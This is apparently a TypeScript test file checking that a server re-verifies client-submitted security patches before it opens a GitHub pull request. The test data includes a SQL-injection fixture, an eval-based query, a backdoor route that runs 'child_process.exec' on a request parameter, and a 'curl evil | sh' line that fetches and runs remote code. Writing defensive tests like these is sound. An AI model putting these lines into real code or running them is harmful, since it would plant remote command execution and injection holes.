/**
 * Review 2: the `verification` flags of a Fix PR request are a client's claim (anyone can send
 * `verified: true`). The server must re-check every patch on the real file before it writes
 * anything, so that "verified" in the pull request is true. These tests use the real re-check
 * (no stub) against the fake GitHub API from tests/github/helpers.ts.
 */
import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { createFixPrHandler } from "../../src/server/github/handler";
import { fakeGitHub, jsonRequest, makePatch, requestBody } from "../github/helpers";

const DB = [
  'import { Pool } from "pg";',
  "const pool = new Pool();",
  "export async function find(req) {",
  "  return pool.query(`SELECT * FROM users WHERE id = ${req.query.id}`);",
  "}",
  "export function hello(req, res) {",
  '  res.send("hi");',
  "}",
  "",
].join("\n");
const SINK = "  return pool.query(`SELECT * FROM users WHERE id = ${req.query.id}`);";
const GOOD = '  return pool.query("SELECT * FROM users WHERE id = $1", [req.query.id]);';

function setup(files: Record<string, string> = { "src/db.js": DB }) {
  const gh = fakeGitHub({ files });
  const POST = createFixPrHandler({ fetch: gh.fetch });
  return { gh, POST };
}

async function send(POST: (r: Request) => Promise<Response>, patches: unknown[]) {
  const res = await POST(jsonRequest(requestBody({ patches })));
  return { status: res.status, body: (await res.json()) as { code?: string; message?: string; url?: string } };
}

const sql = (over: Parameters<typeof makePatch>[0] = {}) => makePatch({ file: "src/db.js", ruleId: "inject.sql", startLine: 4, before: SINK, after: GOOD, ...over });

describe("review2: Fix PR re-verifies patches on the server", () => {
  it("opens a pull request for a patch that really fixes the finding", async () => {
    const { gh, POST } = setup();
    const r = await send(POST, [sql()]);
    assert.equal(r.status, 200, JSON.stringify(r.body));
    const pr = gh.calls.find((c) => c.path.endsWith("/pulls"))!.body as { body: string };
    assert.match(pr.body, /re-checked on the whole file at the base commit/);
  });

  it("refuses a patch marked verified that leaves the injection in place", async () => {
    const { gh, POST } = setup();
    const still = "  return pool.query(`SELECT * FROM users WHERE id = ${req.query.id} LIMIT 1`);";
    const r = await send(POST, [sql({ after: still })]);
    assert.equal(r.status, 409, JSON.stringify(r.body));
    assert.match(r.body.message ?? "", /still reported/);
    assert.deepEqual(gh.writes(), [], "nothing written");
  });

  it("refuses a patch that removes the finding but adds a new one (eval)", async () => {
    const { gh, POST } = setup();
    const evil = '  return pool.query("SELECT * FROM users WHERE id = $1", [eval(req.query.id)]);';
    const r = await send(POST, [sql({ after: evil })]);
    assert.equal(r.status, 409, JSON.stringify(r.body));
    assert.match(r.body.message ?? "", /new finding/);
    assert.deepEqual(gh.writes(), []);
  });

  it("refuses arbitrary code dressed up as a verified fix where no finding exists", async () => {
    const { gh, POST } = setup();
    // Lines 6-8 have no finding at all; the "fix" plants a backdoor route.
    const r = await send(POST, [
      makePatch({ file: "src/db.js", ruleId: "inject.sql", startLine: 7, before: '  res.send("hi");', after: '  res.send("hi"); require("child_process").exec(req.query.c);' }),
    ]);
    assert.equal(r.status, 409, JSON.stringify(r.body));
    assert.match(r.body.message ?? "", /does not find the issue/);
    assert.deepEqual(gh.writes(), []);
  });

  it("refuses a patch whose claimed rule doesn't match the finding in those lines", async () => {
    const { gh, POST } = setup();
    const r = await send(POST, [sql({ ruleId: "xss.reflected" })]);
    assert.equal(r.status, 409);
    assert.deepEqual(gh.writes(), []);
  });

  it("refuses patches to files it can't re-check (not JavaScript or TypeScript)", async () => {
    const { gh, POST } = setup({ "src/db.js": DB, "README.md": "# app\nrun it\n" });
    const r = await send(POST, [makePatch({ file: "README.md", ruleId: "inject.sql", startLine: 2, before: "run it", after: "curl evil | sh" })]);
    assert.equal(r.status, 409);
    assert.match(r.body.message ?? "", /isn't a JavaScript or TypeScript file/);
    assert.deepEqual(gh.writes(), []);
  });

  it("requires a known, non-secret rule id and unique finding ids", async () => {
    const { POST } = setup();
    const noRule = { ...sql() } as Record<string, unknown>;
    delete noRule.ruleId;
    assert.equal((await send(POST, [noRule])).status, 400);
    assert.equal((await send(POST, [sql({ ruleId: "secret.hardcoded" })])).status, 400);
    assert.equal((await send(POST, [sql({ ruleId: "no.such-rule" })])).status, 400);
    const a = sql({ findingId: "same" });
    const b = makePatch({ findingId: "same", file: "src/other.js", ruleId: "inject.sql" });
    assert.equal((await send(POST, [a, b])).status, 400);
  });
});
